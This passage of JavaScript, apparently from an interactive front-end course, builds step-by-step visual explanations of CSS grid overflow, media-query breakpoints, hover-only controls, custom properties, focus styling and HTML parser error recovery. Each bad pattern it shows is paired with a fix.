            const one = (w, label, state) => grid(`${w}px container: one column`, [box(30, 690, label, state)]);
            if (opt === "overflow") {
                const bad = grid("220px container, 240px track", [box(60, 440, "container: 220px", "n-cmp"), box(60, 480, "track: 240px (+20px)", "n-out", 96)].map((b) => ({ ...b, h: 36, y: b.y === 40 ? 34 : 80 })));
                return buildTraceFrames([
                    step(grid("The rule", [box(30, 700, "repeat(auto-fit, minmax(240px, 1fr))", "n-act")]), "goal", [{ t: "cards at least 240px" }, { t: "gap 16px" }], "A dashboard uses <code>repeat(auto-fit, minmax(240px, 1fr))</code>: every card column is at least <code>240px</code>."),
                    step(wide, "960px", [{ t: "3 columns fit" }, { t: "empty one collapses" }, { t: "looks fine", c: "is-done" }], "On a wide screen <code>3</code> columns fit. There are only <code>2</code> cards, so <code>auto-fit</code> collapses the third and each card gets <code>472px</code>."),
                    step(mid, "500px", [{ t: "floor((500 + 16) / 256) = 2", c: "is-done" }], "At <code>500px</code> two columns still fit, each <code>242px</code>."),
                    step(one(400, "1 column: 400px", "n-done"), "400px", [{ t: "floor((400 + 16) / 256) = 1", c: "is-done" }], "At <code>400px</code> only one column fits. It grows to the full width. Still fine."),
                    step(one(240, "1 column: 240px", "n-cmp"), "240px", [{ t: "container = minimum", c: "is-cmp" }], "At <code>240px</code> the column exactly fills the container. This is the last width that works."),
                    step(bad, "220px", [{ t: "260px screen - 40px padding = 220px", c: "is-act" }], "A split window or zoomed phone leaves only <code>220px</code> inside the padding."),
                    step(bad, "minmax rule", [{ t: "min 240px > max 1fr" }, { t: "the minimum wins", c: "is-bad" }], "The track may not go below its <code>240px</code> minimum, even though the container is smaller. The column is <code>20px</code> too wide."),
                    step(bad, "result", [{ t: "horizontal scrollbar", c: "is-bad" }, { t: "cards cut off", c: "is-bad" }], "The page now scrolls sideways. Under zoom this fails the WCAG reflow rule (<code>1.4.10</code>)."),
                    step(bad, "lesson", [{ t: "fixed minimum = fixed floor", c: "is-bad" }, { t: "cap it with min(100%, 240px)", c: "is-done" }], "<b>Conclusion.</b> A bare pixel minimum in <code>minmax()</code> overflows any container narrower than it."),
                ]);
            }
            const safe220 = one(220, "1 column: 220px", "n-done");
            return buildTraceFrames([
                step(grid("The rule", [box(30, 700, "repeat(auto-fit, minmax(min(100%, 240px), 1fr))", "n-act")]), "change", [{ t: "240px -> min(100%, 240px)", c: "is-act" }], "Only the column minimum changes: <code>240px</code> becomes <code>min(100%, 240px)</code>, which picks the smaller of the two."),
                step(wide, "960px", [{ t: "min(960px, 240px) = 240px", c: "is-act" }, { t: "2 cards x 472px", c: "is-done" }], "At <code>960px</code> the minimum is <code>240px</code>. Three columns fit, the empty one collapses, and the cards are <code>472px</code>."),
                step(mid, "500px", [{ t: "min = 240px" }, { t: "2 columns x 242px", c: "is-done" }], "At <code>500px</code> the minimum is still <code>240px</code> and two columns fit."),
                step(one(495, "1 column: 495px", "n-act"), "wrap point", [{ t: "2 x 240 + 16 = 496px", c: "is-act" }], "Below <code>496px</code> two minimum columns plus the gap no longer fit, so the second card wraps. No media query is needed."),
                step(one(240, "1 column: 240px", "n-cmp"), "240px", [{ t: "100% = 240px", c: "is-cmp" }], "At <code>240px</code> both values inside <code>min()</code> are equal."),
                step(safe220, "220px", [{ t: "min(100%, 240px)", c: "is-act" }, { t: "= min(220px, 240px) = 220px", c: "is-done" }], "Below <code>240px</code> the <code>100%</code> side is smaller, so the floor follows the container."),
                step(safe220, "overflow", [{ t: "0px sideways scroll", c: "is-done" }], "The column is exactly <code>220px</code>. Nothing sticks out, even on a zoomed phone."),
                step(one(180, "1 column: 180px", "n-done"), "180px", [{ t: "floor = 180px", c: "is-done" }], "The same rule keeps working in a <code>180px</code> side panel."),
                step(wide, "rule", [{ t: "minmax(min(100%, X), 1fr)", c: "is-done" }], "<b>Conclusion.</b> <code>repeat(auto-fit, minmax(min(100%, 240px), 1fr))</code> wraps on its own and never overflows a narrow container."),
            ]);
        },
    };

    VIZ["t14-media-queries"] = {
        title: "Media Queries Level 4 Range Syntax & rem Breakpoint Zoom Adaptation",
        legend: [["lg-out", "767.6px dead zone!"], ["lg-done", "watertight match"], ["lg-act", "evaluating"]],
        options: [
            { value: "range-rem", label: "Modern: Mobile-First + @media (width >= 48rem)" },
            { value: "dead-zone", label: "Legacy: max-width: 767px / min-width: 768px @ 767.6px" },
        ],
        build(opt = "range-rem") {
            const layout = (title, cols, state = "n-done") =>
                layoutStageSVG(760, 112, title, cols.map((c, i) => ({ x: 30 + i * (700 / cols.length), y: 40, w: 700 / cols.length - 12, h: 46, label: c, state })));
            const step = (pic, label, items, note) => ({ stage: stackHTML(pic, factRow(label, items)), note });
            if (opt === "dead-zone") {
                const two = layout("900px window: desktop rules", ["menu", "content"]);
                const one = layout("600px window: mobile rules", ["menu above content"]);
                const none = layout("767.6px window: neither rule set", ["unstyled blocks"], "n-out");
                const q = [{ t: "@media (max-width: 767px)" }, { t: "@media (min-width: 768px)" }];
                return buildTraceFrames([
                    step(one, "split queries", q, "The stylesheet puts all mobile layout rules in <code>max-width: 767px</code> and all desktop rules in <code>min-width: 768px</code>."),
                    step(one, "600px", [{ t: "600 <= 767 true", c: "is-done" }, { t: "600 >= 768 false" }], "At <code>600px</code> the mobile query matches. The page looks right."),
                    step(two, "900px", [{ t: "900 <= 767 false" }, { t: "900 >= 768 true", c: "is-done" }], "At <code>900px</code> the desktop query matches. Also right."),
                    step(one, "test at 767 / 768", [{ t: "767 -> mobile", c: "is-done" }, { t: "768 -> desktop", c: "is-done" }], "Testing the whole numbers <code>767</code> and <code>768</code> passes too, so the bug looks impossible."),
                    step(one, "scaled screen", [{ t: "1919 device px / 2.5 = 767.6 CSS px", c: "is-act" }], "With display scaling or zoom the viewport can be a fraction. Here <code>1919</code> device pixels at <code>2.5</code> give <code>767.6px</code>."),
                    step(none, "mobile query", [{ t: "767.6 <= 767 false", c: "is-bad" }], "<code>767.6</code> is bigger than <code>767</code>, so the mobile rules do not apply."),
                    step(none, "desktop query", [{ t: "767.6 >= 768 false", c: "is-bad" }], "<code>767.6</code> is smaller than <code>768</code>, so the desktop rules do not apply either."),
                    step(none, "dead zone", [{ t: "767 < width < 768", c: "is-bad" }, { t: "no layout rules", c: "is-bad" }], "Inside this gap the page gets neither layout and falls back to its default styles."),
                    step(one, "fix", [{ t: "base CSS = mobile", c: "is-done" }, { t: "@media (width >= 48rem)", c: "is-done" }], "<b>Conclusion.</b> Write mobile styles as the base and add desktop rules with one <code>width &gt;= 48rem</code> query. There is no gap between <code>&lt;</code> and <code>&gt;=</code>."),
                ]);
            }
            const one = (title) => layout(title, ["one column"]);
            const two = (title) => layout(title, ["sidebar", "content"]);
            return buildTraceFrames([
                step(one("Base CSS, no media query"), "mobile first", [{ t: ".shell { display: grid; gap: 1rem }", c: "is-done" }], "Start with the styles for narrow screens. They apply from <code>0px</code> upward with no query at all."),
                step(one("Add one enhancement"), "query", [{ t: "@media (width >= 48rem)", c: "is-act" }, { t: "two columns inside" }], "Then add the wide layout inside one range query. It reads: width is at least <code>48rem</code>."),
                step(one("390px phone"), "phone", [{ t: "390 >= 768 false" }], "On a <code>390px</code> phone the query is false. The simple one-column base is used."),
                step(one("rem in a query = user's default font size"), "rem", [{ t: "48 x 16px = 768px", c: "is-act" }], "In a media query <code>rem</code> means the browser's default font size. With <code>16px</code> the breakpoint is <code>768px</code>."),
                step(two("800px tablet, 16px font"), "tablet", [{ t: "800 >= 768 true", c: "is-done" }], "An <code>800px</code> tablet matches and gets two columns."),
                step(two("800px tablet, user picks 20px"), "larger text", [{ t: "48 x 20px = 960px", c: "is-act" }], "A low-vision user raises the default font to <code>20px</code>. The breakpoint moves to <code>960px</code>."),
                step(one("800px tablet, 20px font: stays one column"), "result", [{ t: "800 >= 960 false", c: "is-done" }, { t: "large text keeps room" }], "The same tablet now keeps one wide column, so large text is not squeezed. A <code>px</code> breakpoint would not adapt."),
                step(one("767.6px: the base applies"), "fraction", [{ t: "767.6 < 768", c: "is-done" }, { t: "no dead zone" }], "A fractional width such as <code>767.6px</code> simply stays on the base layout. Every width has exactly one answer."),
                step(two("Result"), "rule", [{ t: "mobile base + width >= 48rem", c: "is-done" }], "<b>Conclusion.</b> Use mobile-first base styles and <code>rem</code> range queries. They respect the user's font size and leave no gaps."),
            ]);
        },
    };

    VIZ["q14-responsive-hover-gate"] = {
        title: "Capability Queries: Hover-Only Trap vs (hover: hover) and (pointer: fine)",
        legend: [["lg-out", "unreachable action"], ["lg-done", "accessible on touch, keyboard & mouse"], ["lg-act", "checking capability"]],
        options: [
            { value: "safe", label: "Optimal: Visible Default + (hover: hover) + :focus-within" },
            { value: "trap", label: "Baseline: Unconditional .edit-btn { opacity: 0 }" },
        ],
        build(opt = "safe") {
            const bar = (title, btn, state) => layoutStageSVG(760, 112, title, [
                { x: 30, y: 40, w: 480, h: 46, label: "Billing Pipeline", state: "n-idle" },
                { x: 540, y: 40, w: 190, h: 46, label: btn, state },
            ]);
            const step = (title, btn, state, label, items, note) => ({ stage: stackHTML(bar(title, btn, state), factRow(label, items)), note });
            if (opt === "trap") {
                return buildTraceFrames([
                    step("Project bar", "[Edit]", "n-idle", "goal", [{ t: "a clean look on desktop" }], "A project bar has a title and an <code>Edit</code> button. The designer wants the button to show only on hover."),
                    step("Rule added", "opacity: 0", "n-out", "css", [{ t: ".edit-btn { opacity: 0 }", c: "is-act" }, { t: ".bar:hover .edit-btn { opacity: 1 }" }], "The button is hidden for everyone and shown again only while the bar is hovered."),
                    step("Mouse over the bar", "[Edit]", "n-done", "mouse", [{ t: ":hover true", c: "is-done" }], "With a mouse it works, so it passes a test on the designer's laptop."),
                    step("1024px tablet, touch", "invisible", "n-out", "touch", [{ t: "no hover before a tap", c: "is-bad" }], "A tablet is wide, but a finger cannot hover. The user sees no button and does not know it exists."),
                    step("Wide is not the same as mouse", "invisible", "n-out", "width query", [{ t: "width >= 48rem is true", c: "is-cmp" }, { t: "says nothing about the pointer", c: "is-bad" }], "A width query cannot help: it measures space, not the kind of input."),
                    step("Invisible but still tappable", "invisible", "n-act", "stray tap", [{ t: "opacity: 0 still receives clicks", c: "is-bad" }], "The hidden button still takes taps, so a user can trigger <code>Edit</code> by accident."),
                    step("Keyboard Tab", "focused, unseen", "n-out", "keyboard", [{ t: "focus on button", c: "is-act" }, { t: ":hover false", c: "is-bad" }], "A keyboard user can Tab to the button, but nothing is hovered, so focus lands on something invisible."),
                    step("Who is left out", "invisible", "n-out", "verdict", [{ t: "touch users", c: "is-bad" }, { t: "keyboard users", c: "is-bad" }, { t: "mouse users fine", c: "is-done" }], "<b>Conclusion.</b> Never hide an action with <code>opacity: 0</code> for everyone. Hover does not exist for touch or keyboard."),
                ]);
            }
            return buildTraceFrames([
                step("Default: always visible", "[Edit]", "n-done", "base css", [{ t: ".edit-btn: no opacity rule", c: "is-done" }], "Start safe: the <code>Edit</code> button is visible by default on every device."),
                step("Narrow layout", "[Edit]", "n-done", "layout", [{ t: "< 48rem: grid", c: "is-done" }, { t: ">= 48rem: flex, space-between" }], "Layout and input are separate questions. A <code>width &gt;= 48rem</code> query only changes how the bar is arranged."),
                step("Ask about the input", "[Edit]", "n-act", "query", [{ t: "@media (hover: hover) and (pointer: fine)", c: "is-act" }], "The hiding rule goes inside a query that asks whether the main pointer can hover and is precise, like a mouse."),
                step("Phone or tablet", "[Edit]", "n-done", "touch", [{ t: "hover: none" }, { t: "query false", c: "is-done" }], "On a touch device the query is false, so the hiding rule is never applied. The button stays visible."),
                step("Laptop with mouse, pointer elsewhere", "opacity: 0", "n-cmp", "mouse", [{ t: "query true", c: "is-act" }, { t: "opacity: 0" }], "With a mouse the query is true, so the button is quietly hidden until it is needed."),
                step("Pointer enters the bar", "[Edit]", "n-done", "hover", [{ t: ".project-bar:hover .edit-btn { opacity: 1 }", c: "is-act" }], "Moving the pointer over the bar fades the button in over <code>150ms</code>."),
                step("Keyboard Tab into the bar", "[Edit] focused", "n-done", "keyboard", [{ t: ".project-bar:focus-within .edit-btn { opacity: 1 }", c: "is-act" }], "When Tab moves focus onto the button, <code>:focus-within</code> matches the bar and the button appears."),
                step("Focus leaves the bar", "opacity: 0", "n-cmp", "blur", [{ t: "no hover, no focus inside" }], "When both the pointer and the focus are gone, the button hides again."),
                step("All three inputs can reach it", "[Edit]", "n-done", "rule", [{ t: "touch: visible", c: "is-done" }, { t: "mouse: hover", c: "is-done" }, { t: "keyboard: focus", c: "is-done" }], "<b>Conclusion.</b> Keep actions visible by default, hide them only inside <code>(hover: hover) and (pointer: fine)</code>, and pair <code>:hover</code> with <code>:focus-within</code>."),
            ]);
        },
    };

    VIZ["t15-custom-props-states"] = {
        title: "Live DOM Scoping of --custom-properties & Explicit Compositor Transitions",
        legend: [["lg-done", "inherited / scoped token"], ["lg-act", "local subtree override"]],
        build() {
            const W = 800, H = 220;
            const nodes = {
                root: { x: 290, y: 12, w: 220, h: 40, label: ":root", sub: "--accent: sky" },
                btn1: { x: 80, y: 124, w: 230, h: 44, label: "button.btn", sub: "var(--accent)" },
                danger: { x: 470, y: 84, w: 260, h: 40, label: "section[data-tone='danger']", sub: "" },
                btn2: { x: 485, y: 162, w: 230, h: 42, label: "button.btn", sub: "var(--accent)" },
            };
            const edges = [{ a: "root", b: "btn1" }, { a: "root", b: "danger" }, { a: "danger", b: "btn2" }];
            const tree = (n, sub, e = {}) => scene(W, H, nodes, edges, { n, sub, e });
            const sky = { root: "--accent: #0284c7", btn1: "color = #0284c7", danger: "--accent: #f43f5e", btn2: "color = #f43f5e" };
            const step = (pic, label, items, note) => ({ stage: stackHTML(pic, factRow(label, items)), note });
            return buildTraceFrames([
                step(tree({ root: "n-act" }, { root: sky.root, btn1: "color = ?", danger: "", btn2: "color = ?" }), "css", [{ t: ":root { --accent: #0284c7 }", c: "is-act" }], "<code>:root</code> declares one token, <code>--accent: #0284c7</code>. Both buttons use <code>var(--accent, #2dd4bf)</code>."),
                step(tree({ root: "n-done", btn1: "n-act" }, { root: sky.root, btn1: sky.btn1, danger: "", btn2: "color = ?" }, { "root>btn1": "e-act" }), "inherit", [{ t: "token flows down the DOM", c: "is-act" }], "The first button has no <code>--accent</code> of its own, so it inherits the value from <code>:root</code> and renders sky blue."),
                step(tree({ root: "n-done", btn1: "n-done", danger: "n-act" }, sky, { "root>danger": "e-act" }), "override", [{ t: "[data-tone='danger'] { --accent: #f43f5e }", c: "is-act" }], "A section sets <code>--accent: #f43f5e</code> on itself. This changes the value only for the section and what is inside it."),
                step(tree({ root: "n-done", btn1: "n-done", danger: "n-done", btn2: "n-act" }, sky, { "danger>btn2": "e-act" }), "same class", [{ t: ".btn is unchanged", c: "is-done" }], "The second button uses the same <code>.btn</code> rule but takes the nearest value, so it renders rose. The first stays blue."),
                step(tree({ root: "n-act", btn1: "n-act", danger: "n-done", btn2: "n-done" }, { ...sky, root: "--accent: teal", btn1: "color = teal" }, { "root>btn1": "e-act" }), "live update", [{ t: "root.style.setProperty('--accent', 'teal')", c: "is-act" }], "Variables are live. Changing the root value at run time repaints the first button teal. The rose section keeps its own value. A Sass <code>$var</code> could not do this."),
                step(tree({ root: "n-out", btn1: "n-act", danger: "n-done", btn2: "n-done" }, { ...sky, root: "--accent not set", btn1: "color = #2dd4bf" }), "fallback", [{ t: "var(--accent, #2dd4bf)", c: "is-act" }], "If <code>--accent</code> is not set anywhere above an element, <code>var()</code> uses the fallback <code>#2dd4bf</code>."),
                step(tree({ root: "n-out", btn1: "n-out", danger: "n-done", btn2: "n-done" }, { ...sky, root: "--accent: 20px", btn1: "color = inherited" }), "wrong type", [{ t: "color: 20px is invalid", c: "is-bad" }, { t: "fallback NOT used", c: "is-bad" }], "If <code>--accent</code> is <code>20px</code>, the value exists, so the fallback is skipped. <code>color</code> becomes unset and takes the inherited colour."),
                step(tree({ root: "n-done", btn1: "n-act", danger: "n-done", btn2: "n-done" }, sky), "state", [{ t: "Tab -> :focus-visible ring", c: "is-done" }, { t: "mouse click -> no ring", c: "is-cmp" }], "Back to <code>#0284c7</code>. Keyboard Tab onto a button matches <code>:focus-visible</code> and draws a ring. A mouse click on a button does not."),
                step(tree({ root: "n-done", btn1: "n-act", danger: "n-done", btn2: "n-done" }, sky), "motion", [{ t: "transition: transform 180ms, background-color 150ms", c: "is-done" }, { t: "transition: all", c: "is-bad" }], "List the exact properties to animate. <code>transition: all</code> would also animate later changes to <code>width</code> or <code>padding</code> and run layout on every frame."),
                step(tree({ root: "n-done", btn1: "n-done", danger: "n-done", btn2: "n-done" }, sky), "rule", [{ t: "scope tokens in the DOM", c: "is-done" }], "<b>Conclusion.</b> Custom properties inherit down the live tree, so one override re-themes a whole subtree. Pair them with <code>:focus-visible</code> and explicit transitions."),
            ]);
        },
    };

    VIZ["q15-focus-within-tokens"] = {
        title: "Composite Search Pill: outline: none + transition: all vs :focus-within",
        legend: [["lg-out", "keyboard blind / unplanned motion"], ["lg-done", "composite ring + fast transition"], ["lg-act", "user action"]],
        options: [
            { value: "clean", label: "Optimal: :focus-within Pill + :focus-visible CTA" },
            { value: "bad", label: "Baseline: outline: none + transition: all 300ms" },
        ],
        build(opt = "clean") {
            const W = 760;
            const pill = (title, input, inState, btn, btnState) => {
                let s = bandHTML(12, 10, W - 24, 92, title);
                s += boxHTML(30, 40, 500, 46, input, inState);
                s += boxHTML(560, 40, 170, 46, btn, btnState);
                return svgHTML(W, 112, s);
            };
            const step = (pic, label, items, note) => ({ stage: stackHTML(pic, factRow(label, items)), note });
            if (opt === "bad") {
                const idle = (t) => pill(t, "search input", "n-idle", "[Run]", "n-idle");
                return buildTraceFrames([
                    step(idle("Search pill at rest"), "css", [{ t: "input:focus, button:focus { outline: none }", c: "is-act" }, { t: "transition: all 300ms" }], "A search pill holds an input and a <code>Run</code> button. The CSS removes both outlines and animates <code>all</code>."),
                    step(idle("Mouse click in the input"), "mouse", [{ t: "text cursor is the only clue", c: "is-cmp" }], "A mouse user sees at least a blinking text cursor, so the problem is easy to miss."),
                    step(idle("Tab to the input"), "keyboard", [{ t: "no ring", c: "is-bad" }, { t: "pill border unchanged", c: "is-bad" }], "A keyboard user tabs in. The outline is gone and the outer pill has no focus style, so nothing shows where focus is."),
                    step(idle("Tab to the Run button"), "keyboard", [{ t: "focus on [Run]" }, { t: "looks the same as before", c: "is-bad" }], "Tab again. The button has focus but looks exactly the same. This fails WCAG <code>2.4.7</code> Focus Visible."),
                    step(idle("Enter or Space"), "guesswork", [{ t: "will this submit?", c: "is-bad" }], "The user cannot tell whether <code>Enter</code> will press the button or whether focus is somewhere else."),
                    step(pill("Window crosses a breakpoint", "padding 6px -> 12px", "n-act", "[Run]", "n-act"), "transition: all", [{ t: "layout on every frame for 300ms", c: "is-bad" }], "A media query changes <code>padding</code>. With <code>all</code>, the size change is animated and layout runs on every frame."),
                    step(pill("Theme or class change", "colors, size, font", "n-out", "[Run]", "n-out"), "surprise motion", [{ t: "every changed value animates", c: "is-bad" }], "Any later class or theme change also slides for <code>300ms</code>, including values nobody planned to animate."),
                    step(idle("Result"), "verdict", [{ t: "invisible focus", c: "is-bad" }, { t: "unplanned animation", c: "is-bad" }], "<b>Conclusion.</b> Do not use <code>outline: none</code> without a replacement, and do not use <code>transition: all</code>."),
                ]);
            }
            const rest = (t) => pill(t, "search input", "n-idle", "[Run]", "n-idle");
            return buildTraceFrames([
                step(rest("Search pill at rest"), "css", [{ t: ".search-pill:focus-within", c: "is-act" }, { t: "button:focus-visible" }, { t: "--pill-accent: teal" }], "The pill draws the focus style for the input, and the button draws its own. Both read the token <code>--pill-accent</code>."),
                step(pill("Focus in the input", "typing…  (pill glows)", "n-done", "[Run]", "n-idle"), ":focus-within", [{ t: "border = accent", c: "is-done" }, { t: "+ 3px glow", c: "is-done" }], "Click or Tab into the input. The pill matches <code>:focus-within</code> and gets an accent border and glow. Removing the input's own outline is safe because of this."),
                step(pill("Tab to the button", "pill still glows", "n-done", "[Run] + ring", "n-done"), ":focus-visible", [{ t: "2px #f8fafc ring, offset 2px", c: "is-done" }, { t: "pill stays lit", c: "is-done" }], "Tab to <code>Run</code>. A light ring shows on the button, and the pill stays lit because focus is still inside it."),
                step(pill("Mouse click on the button", "pill glows", "n-done", "[Run] no ring", "n-act"), "mouse", [{ t: ":focus-visible false", c: "is-cmp" }, { t: ":active scale(0.97)", c: "is-act" }], "A mouse click gives no ring on the button. It shrinks slightly with <code>transform: scale(0.97)</code>."),
                step(rest("Focus leaves"), "blur", [{ t: "glow fades in 150ms", c: "is-act" }], "When focus leaves the pill, <code>:focus-within</code> stops matching and border and shadow fade back."),
                step(pill("Window crosses a breakpoint", "new padding, at once", "n-act", "[Run]", "n-idle"), "transitions", [{ t: "border-color, box-shadow", c: "is-done" }, { t: "transform, filter", c: "is-done" }, { t: "padding: not animated", c: "is-cmp" }], "Only the listed properties animate. A size change from a media query is applied immediately."),
                step(pill("Inside [data-tone='danger']", "rose border and glow", "n-out", "rose [Run]", "n-out"), "token", [{ t: "--pill-accent: #f43f5e", c: "is-act" }], "A parent sets <code>--pill-accent: #f43f5e</code>. Border, glow and button turn rose with no new component selectors."),
                step(pill("Forced colours (high contrast)", "outline shows", "n-done", "[Run]", "n-idle"), "backup", [{ t: "outline: 2px solid transparent", c: "is-done" }], "High-contrast mode drops shadows. The pill's transparent outline is painted there, so focus is still visible."),
                step(pill("Result", "clear focus everywhere", "n-done", "[Run]", "n-done"), "rule", [{ t: ":focus-within for the group", c: "is-done" }, { t: ":focus-visible for the control", c: "is-done" }], "<b>Conclusion.</b> Style the whole control with <code>:focus-within</code>, buttons with <code>:focus-visible</code>, and animate only named properties."),
            ]);
        },
    };
});

/* ==========================================================================
   UNITS 4 & 5 — ADVANCED: HTML5 PARSER, A11Y, TOP LAYER, @LAYER, :HAS(),
   STACKING CONTEXTS, SUBGRID, @CONTAINER & ANCHOR POSITIONING (Topics 17–29)
   ========================================================================== */

window.COURSE_VIZ_PLUGINS.push((api) => {
    const {
        VIZ,
        cellsHTML,
        dataGridHTML,
        svgHTML,
        boxHTML,
        capHTML,
        bandHTML,
        arrowHTML,
        panesHTML,
        scene,
        rowHTML,
        stackHTML,
    } = api;

    const layoutStageSVG = (W, H, outerLabel, boxes) => {
        let s = bandHTML(12, 10, W - 24, H - 20, outerLabel);
        boxes.forEach((b) => {
            s += boxHTML(b.x, b.y, b.w, b.h, b.label, b.state || "n-idle", b.sub || "");
        });
        return svgHTML(W, H, s);
    };

    const trace = (steps) => steps.map((st) => ({ stage: st.stage, note: st.note }));

    /* Like rowHTML, but "is-out" chips are red without the strike-through */
    const flagRow = (label, items) =>
        rowHTML(label, `<div class="chips">${items
            .map((it) =>
                it.c === "is-out"
                    ? `<span class="pane-item is-out">${escText(it.t)}</span>`
                    : `<span class="chip${it.c ? ` ${it.c}` : ""}">${escText(it.t)}</span>`
            )
            .join("")}</div>`);
    const escText = (v) => String(v).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" }[c]));
    /* A row of named items that sizes to its text (cells clip long words); takes cellsHTML-style marks */
    const namedRow = (label, names, marks = {}, tags = {}) => {
        const cls = { "is-active": "is-act", "is-done": "is-done", "is-out": "is-out", "is-cmp": "is-cmp" };
        return flagRow(label, names.map((name, i) => ({ t: tags[i] ? `${name} · ${tags[i]}` : name, c: cls[marks[i]] || "" })));
    };

    VIZ["t17-html5-parser"] = {
        title: "HTML5 Tree Builder Error Recovery: <p>Intro <div>Box</div></p>",
        legend: [["lg-act", "current token"], ["lg-out", "implicit close / phantom node"], ["lg-done", "constructed DOM sibling"]],
        build() {
            const tokens = ["<p>", "Intro ", "<div>", "Box", "</div>", "</p>"];
            const f = (at, tag, stack, dom, note) => {
                const marks = {};
                for (let i = 0; i < Math.min(at, tokens.length); i++) marks[i] = "is-done";
                if (at >= 0 && at < tokens.length) marks[at] = tag.startsWith("!") ? "is-out" : "is-active";
                return {
                    stage: stackHTML(
                        namedRow("Tokens", tokens, marks, at >= 0 && at < tokens.length && tag ? { [at]: tag.replace("!", "") } : {}),
                        rowHTML("Open stack", [{ t: stack, c: "is-act" }]),
                        panesHTML([{ title: "DOM under <body>", items: dom, empty: "nothing yet" }])
                    ),
                    note,
                };
            };
            const p = { text: "<p>", cls: "is-act" };
            const pt = { text: "<p> \"Intro \"", cls: "is-done" };
            const div = { text: "<div>", cls: "is-act" };
            const divT = { text: "<div> \"Box\"", cls: "is-done" };
            const ghost = { text: "<p></p>  (empty)", cls: "is-out" };
            return trace([
                f(-1, "", "html, body", [], "The source is <code>&lt;p&gt;Intro &lt;div&gt;Box&lt;/div&gt;&lt;/p&gt;</code>. The author expects one paragraph with a box inside. The tree builder reads it token by token."),
                f(0, "open p", "html, body, p", [p], "Token <code>&lt;p&gt;</code>: a paragraph is created and pushed onto the stack of open elements."),
                f(1, "text", "html, body, p", [pt], "Text <code>Intro </code> is added inside the open paragraph."),
                f(2, "!not allowed", "html, body, p", [pt], "Token <code>&lt;div&gt;</code>: a paragraph may hold only phrasing content, and <code>&lt;div&gt;</code> is flow content."),
                f(2, "p closed", "html, body, div", [pt, div], "The parser closes the <code>&lt;p&gt;</code> first, without any error. Then it opens the <code>&lt;div&gt;</code> next to it, not inside it."),
                f(3, "text", "html, body, div", [pt, divT], "Text <code>Box</code> goes into the <code>&lt;div&gt;</code>."),
                f(4, "close", "html, body", [pt, divT], "Token <code>&lt;/div&gt;</code> pops the <code>&lt;div&gt;</code> off the stack."),
                f(5, "!stray", "html, body", [pt, divT], "Token <code>&lt;/p&gt;</code>: there is no open paragraph to close any more."),
                f(5, "!new p", "html, body", [pt, divT, ghost], "The recovery rule for a stray <code>&lt;/p&gt;</code> is to create an empty <code>&lt;p&gt;&lt;/p&gt;</code> and close it."),
                f(6, "", "html, body", [pt, divT, ghost], "<b>Conclusion.</b> One intended element became three siblings. A <code>p div</code> selector matches nothing and server-rendered apps report a hydration mismatch. Keep flow content out of <code>&lt;p&gt;</code>."),
            ]);
        },
    };

    VIZ["q17-parser-autoclose"] = {
        title: "Tooltip Inside Paragraph: Flow <div> Split vs Phrasing <span>",
        legend: [["lg-out", "DOM split / hydration crash"], ["lg-done", "intact <p> subtree"]],
        options: [
            { value: "phrasing", label: "Optimal: Phrasing <span role='tooltip'> + CSS display:block" },
            { value: "split", label: "Baseline: <div class='tooltip-box'> Inside <p>" },
        ],
        build(opt = "phrasing") {
            const f = (stack, title, items, note) => ({
                stage: stackHTML(rowHTML("Open stack", [{ t: stack, c: "is-act" }]), panesHTML([{ title, items }])),
                note,
            });
            const t = (text, cls) => ({ text, cls });
            if (opt === "split") {
                const lead = t("<p class='lead'> \"Hover \"", "is-done");
                const trig = t("  <span class='trigger'> \"SLA\"", "is-done");
                const tip = t("<div class='tooltip-box'> \"99.99% uptime\"", "is-out");
                const tail = t("text \"for details.\"", "is-out");
                const dom = "DOM under <main>";
                return trace([
                    f("main", "Source HTML", [t("<p class='lead'> Hover", "is-act"), t("  <span class='trigger'> SLA", "is-act"), t("    <div class='tooltip-box'>…</div>", "is-act"), t("  </span> for details. </p>", "is-act")], "The tooltip is a <code>&lt;div&gt;</code> inside a <code>&lt;span&gt;</code> inside a <code>&lt;p&gt;</code>."),
                    f("main, p", dom, [t("<p class='lead'> \"Hover \"", "is-act")], "The parser opens <code>p.lead</code> and adds the text <code>Hover</code>."),
                    f("main, p, span", dom, [lead, t("  <span class='trigger'> \"SLA\"", "is-act")], "It opens <code>span.trigger</code> inside the paragraph and adds <code>SLA</code>."),
                    f("main", dom, [lead, trig], "Next comes <code>&lt;div&gt;</code>. It may not be inside a <code>&lt;p&gt;</code>, so the paragraph is closed, and the open <code>&lt;span&gt;</code> is closed with it."),
                    f("main, div", dom, [lead, trig, tip], "The <code>div.tooltip-box</code> is placed outside the paragraph, as its sibling."),
                    f("main", dom, [lead, trig, tip, tail], "The <code>&lt;/span&gt;</code> no longer matches anything and is ignored. <code>for details.</code> becomes loose text in <code>&lt;main&gt;</code>."),
                    f("main", dom, [lead, trig, tip, tail, t("<p></p>  (empty)", "is-out")], "The final <code>&lt;/p&gt;</code> has no open paragraph, so the parser creates an empty one."),
                    f("main", "What breaks", [t(".lead .tooltip-box matches 0 elements", "is-out"), t("\"for details.\" has no .lead style", "is-out"), t("hydration mismatch in React / Vue", "is-out")], "The CSS never reaches the tooltip, the sentence is split, and a framework finds a DOM that differs from what it rendered."),
                    f("main", "Why", [t("parser looks at TAG NAMES", "is-act"), t("CSS display is applied later", "is-cmp")], "<b>Conclusion.</b> <code>display: inline</code> on a <code>&lt;div&gt;</code> cannot help, because the parser only looks at tag names. Do not put flow elements inside <code>&lt;p&gt;</code>."),
                ]);
            }
            const lead = t("<p class='lead'> \"Hover \"", "is-done");
            const trig = t("  <span class='trigger'> \"SLA\"", "is-done");
            const tip = t("    <span id='sla-tip' role='tooltip'>", "is-done");
            const dom = "DOM under <main>";
            return trace([
                f("main", "Fixed source HTML", [t("<p class='lead'> Hover", "is-act"), t("  <span class='trigger' tabindex='0'> SLA", "is-act"), t("    <span role='tooltip'>…</span>", "is-act"), t("  </span> for details. </p>", "is-act")], "The only change: the tooltip box is now a <code>&lt;span&gt;</code> instead of a <code>&lt;div&gt;</code>."),
                f("main, p", dom, [t("<p class='lead'> \"Hover \"", "is-act")], "The parser opens <code>p.lead</code> and adds <code>Hover</code>."),
                f("main, p, span", dom, [lead, t("  <span class='trigger'> \"SLA\"", "is-act")], "It opens <code>span.trigger</code> and adds <code>SLA</code>."),
                f("main, p, span, span", dom, [lead, trig, t("    <span id='sla-tip' role='tooltip'>", "is-act")], "A <code>&lt;span&gt;</code> is phrasing content, so it is allowed here. Nothing is closed early."),
